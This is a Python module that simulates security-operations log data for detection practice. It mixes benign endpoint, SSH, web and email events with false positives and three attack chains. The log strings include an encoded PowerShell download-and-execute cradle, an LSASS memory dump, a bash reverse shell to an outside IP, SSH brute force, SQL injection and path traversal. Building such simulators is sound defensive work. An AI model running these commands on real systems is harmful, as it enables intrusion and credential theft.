"""Realistic multi-source SOC telemetry and attack scenario simulator."""

from __future__ import annotations

import base64
import json
import random
from datetime import datetime, timedelta, timezone
from typing import Any

from soc.parsers import parse_log_blob


def _ps_b64(script: str) -> str:
    """Encode PowerShell script in UTF-16LE Base64 just like -EncodedCommand."""
    return base64.b64encode(script.encode("utf-16-le")).decode("ascii")


def generate_simulation_logs(base_time: datetime | None = None) -> list[dict[str, Any]]:
    """Generate ~105 realistic raw logs spanning benign traffic, false positives, and 3 attack chains."""
    now = base_time or datetime.now(timezone.utc)
    start = now - timedelta(minutes=55)
    raw_lines: list[str] = []

    def ts(offset_seconds: int) -> str:
        return (start + timedelta(seconds=offset_seconds)).isoformat()

    def nginx_ts(offset_seconds: int) -> str:
        return (start + timedelta(seconds=offset_seconds)).strftime("%d/%b/%Y:%H:%M:%S +0000")

    # 1. Baseline benign corporate Windows endpoint activity (30 events)
    benign_procs = [
        ("WS-FINANCE-04", "10.10.1.15", "j.miller", "explorer.exe", "chrome.exe", '"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe"'),
        ("WS-FINANCE-04", "10.10.1.15", "j.miller", "explorer.exe", "OUTLOOK.EXE", '"C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE"'),
        ("WS-HR-02", "10.10.1.22", "s.patel", "explorer.exe", "ms-teams.exe", '"C:\\Program Files\\Teams\\ms-teams.exe"'),
        ("WS-HR-02", "10.10.1.22", "s.patel", "cmd.exe", "git.exe", '"C:\\Program Files\\Git\\cmd\\git.exe" status'),
        ("DC-01", "10.10.2.10", "SYSTEM", "services.exe", "svchost.exe", "C:\\Windows\\System32\\svchost.exe -k netsvcs"),
    ]
    for i in range(30):
        host, ip, user, parent, proc, cmd = benign_procs[i % len(benign_procs)]
        raw_lines.append(
            json.dumps(
                {
                    "timestamp": ts(i * 95 + 10),
                    "logsource": "windows_sysmon",
                    "event_id": 1,
                    "event_type": "process_create",
                    "host": host,
                    "src_ip": ip,
                    "user": user,
                    "parent_process": parent,
                    "process_name": proc,
                    "command_line": cmd,
                }
            )
        )

    # 2. Baseline benign Linux Bastion activity (15 events)
    devs = [("a.chen", "10.10.1.40"), ("m.garcia", "10.10.1.44"), ("k.nguyen", "10.10.1.48")]
    for i in range(15):
        user, ip = devs[i % len(devs)]
        raw_lines.append(
            f"{ts(i * 180 + 25)} BASTION-01 sshd[{1100 + i}]: Accepted publickey for {user} from {ip} port {52100 + i} ssh2"
        )

    # 3. Baseline benign Nginx web traffic (25 events)
    paths = ["/index.html", "/assets/app.css", "/api/health", "/pricing", "/docs/getting-started"]
    visitors = ["203.0.113.14", "198.51.100.25", "192.0.2.88", "203.0.113.71"]
    for i in range(25):
        uri = paths[i % len(paths)]
        ip = visitors[i % len(visitors)]
        raw_lines.append(
            f'{ip} - - [{nginx_ts(i * 110 + 40)}] "GET {uri} HTTP/1.1" 200 {1420 + i * 37} "https://acmecorp.example/" "Mozilla/5.0 (X11; Linux x86_64)"'
        )

    # 4. Baseline clean emails (5 events)
    for i in range(5):
        raw_lines.append(
            json.dumps(
                {
                    "timestamp": ts(i * 400 + 60),
                    "logsource": "email_gateway",
                    "event_type": "email_received",
                    "host": "MAIL-GW-01",
                    "src_ip": "192.0.2.200",
                    "sender": f"alerts@vendor{i}.com",
                    "recipient": "team@acmecorp.example",
                    "subject": f"Monthly Billing Statement #{1040 + i}",
                    "attachment_name": "statement.pdf",
                    "attachment_hash": "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
                    "auth_summary": "spf=pass dkim=pass dmarc=pass",
                    "urls": ["https://vendor0.com/billing"],
                }
            )
        )

    # --- FALSE POSITIVE SCENARIO 1: Authorized SCCM PowerShell Inventory Script ---
    sccm_script = "Get-CimInstance Win32_OperatingSystem | Select-Object Caption, Version"
    raw_lines.append(
        json.dumps(
            {
                "timestamp": ts(900),
                "logsource": "windows_sysmon",
                "event_id": 1,
                "event_type": "process_create",
                "host": "IT-ADMIN-01",
                "src_ip": "10.10.1.99",
                "user": "svc_sccm",
                "parent_process": "CcmExec.exe",
                "process_name": "powershell.exe",
                "command_line": f"powershell.exe -NoProfile -NonInteractive -EncodedCommand {_ps_b64(sccm_script)}",
            }
        )
    )

    # --- FALSE POSITIVE SCENARIO 2: Authorized Internal Nessus Vulnerability Scan (10x 404s) ---
    nessus_paths = [
        "/phpMyAdmin/", "/server-status", "/.git/HEAD", "/backup.zip", "/cgi-bin/test.cgi",
        "/jmx-console/", "/manager/html", "/actuator/env", "/robots.txt.bak", "/web.config"
    ]
    for idx, p in enumerate(nessus_paths):
        raw_lines.append(
            f'10.20.5.50 - - [{nginx_ts(1200 + idx * 4)}] "GET {p} HTTP/1.1" 404 162 "-" "Nessus SOAP v2.4 (Internal Scan)"'
        )

    # --- FALSE POSITIVE SCENARIO 3: Misconfigured Newsletter Failing DMARC ---
    raw_lines.append(
        json.dumps(
            {
                "timestamp": ts(1450),
                "logsource": "email_gateway",
                "event_type": "email_received",
                "host": "MAIL-GW-01",
                "src_ip": "198.51.100.12",
                "sender": "events@marketing-partner.org",
                "recipient": "s.patel@acmecorp.example",
                "subject": "2026 Cloud Security Summit - Early Bird Invite",
                "attachment_name": "",
                "attachment_hash": "",
                "auth_summary": "spf=pass dkim=none dmarc=fail",
                "urls": ["https://marketing-partner.org/summit"],
            }
        )
    )

    # --- ATTACK CHAIN 1: Phishing -> Encoded PowerShell -> Persistence -> LSASS Dump ---
    raw_lines.append(
        json.dumps(
            {
                "timestamp": ts(1800),
                "logsource": "email_gateway",
                "event_type": "email_received",
                "host": "MAIL-GW-01",
                "src_ip": "198.51.100.66",
                "sender": "security-alert@micr0soft-login-verify.com",
                "recipient": "j.miller@acmecorp.example",
                "subject": "URGENT: Unrecognized Sign-In - Verify Invoice_Q4",
                "attachment_name": "Invoice_Q4_Urgent.xlsm",
                "attachment_hash": "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08",
                "auth_summary": "spf=fail dkim=fail dmarc=fail",
                "urls": ["https://micr0soft-login-verify.com/oauth2/authorize"],
            }
        )
    )

    malicious_ps = "IEX (New-Object Net.WebClient).DownloadString('http://cdn-update-telemetry.xyz/stage2.ps1')"
    raw_lines.append(
        json.dumps(
            {
                "timestamp": ts(1920),
                "logsource": "windows_sysmon",
                "event_id": 1,
                "event_type": "process_create",
                "host": "WS-FINANCE-04",
                "src_ip": "10.10.1.15",
                "user": "j.miller",
                "parent_process": "WINWORD.EXE",
                "process_name": "powershell.exe",
                "command_line": f"powershell.exe -NoP -W Hidden -Enc {_ps_b64(malicious_ps)}",
            }
        )
    )

    raw_lines.append(
        json.dumps(
            {
                "timestamp": ts(1965),
                "logsource": "windows_sysmon",
                "event_id": 1,
                "event_type": "process_create",
                "host": "WS-FINANCE-04",
                "src_ip": "10.10.1.15",
                "user": "j.miller",
                "parent_process": "powershell.exe",
                "process_name": "schtasks.exe",
                "command_line": 'schtasks.exe /create /tn "OneDriveTelemetrySync" /tr "C:\\Users\\j.miller\\AppData\\Local\\Temp\\updater.exe" /sc onlogon',
            }
        )
    )

    raw_lines.append(
        json.dumps(
            {
                "timestamp": ts(2040),
                "logsource": "windows_sysmon",
                "event_id": 10,
                "event_type": "process_access",
                "host": "WS-FINANCE-04",
                "src_ip": "10.10.1.15",
                "user": "j.miller",
                "process_name": "procdump64.exe",
                "target_image": "C:\\Windows\\System32\\lsass.exe",
                "command_line": "procdump64.exe -accepteula -ma lsass.exe C:\\Users\\j.miller\\AppData\\Local\\Temp\\lsass.dmp",
                "file_hash": "44d88612fea8a8f36de82e1278abb02f",
            }
        )
    )

    # --- ATTACK CHAIN 2: SSH Brute Force -> Successful Login -> Sudo Fail -> Reverse Shell ---
    brute_users = ["root", "admin", "ubuntu", "postgres", "oracle", "deploy"]
    for idx, u in enumerate(brute_users):
        raw_lines.append(
            f"{ts(2300 + idx * 9)} BASTION-01 sshd[441{idx}]: Failed password for {u} from 185.220.101.42 port {41000 + idx} ssh2"
        )
    raw_lines.append(
        f"{ts(2365)} BASTION-01 sshd[4490]: Accepted password for deploy from 185.220.101.42 port 41099 ssh2"
    )
    raw_lines.append(
        f"{ts(2410)} BASTION-01 sudo: deploy : user NOT in sudoers ; TTY=pts/2 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/bash"
    )
    raw_lines.append(
        f"{ts(2455)} BASTION-01 auditd[4520]: USER=deploy SRC=185.220.101.42 CMD=bash -i >& /dev/tcp/45.155.205.91/4444 0>&1"
    )

    # --- ATTACK CHAIN 3: Web Directory Recon Burst -> SQL Injection & Path Traversal ---
    recon_paths = [
        "/admin", "/.env", "/wp-login.php", "/config.php.bak",
        "/api/v1/debug", "/.aws/credentials", "/phpmyadmin", "/console", "/actuator/heapdump"
    ]
    for idx, p in enumerate(recon_paths):
        raw_lines.append(
            f'103.145.13.77 - - [{nginx_ts(2700 + idx * 5)}] "GET {p} HTTP/1.1" 404 162 "-" "gobuster/3.6"'
        )
    raw_lines.append(
        f'103.145.13.77 - - [{nginx_ts(2760)}] "GET /api/users?id=1%27%20OR%201=1-- HTTP/1.1" 200 18492 "-" "sqlmap/1.8"'
    )
    raw_lines.append(
        f'103.145.13.77 - - [{nginx_ts(2785)}] "GET /download?file=../../../../etc/passwd HTTP/1.1" 403 194 "-" "curl/8.4.0"'
    )

    # Shuffle slightly? Keep chronological order for correlation, then parse
    events = parse_log_blob("\n".join(raw_lines))
    events.sort(key=lambda e: e["timestamp"])
    return events
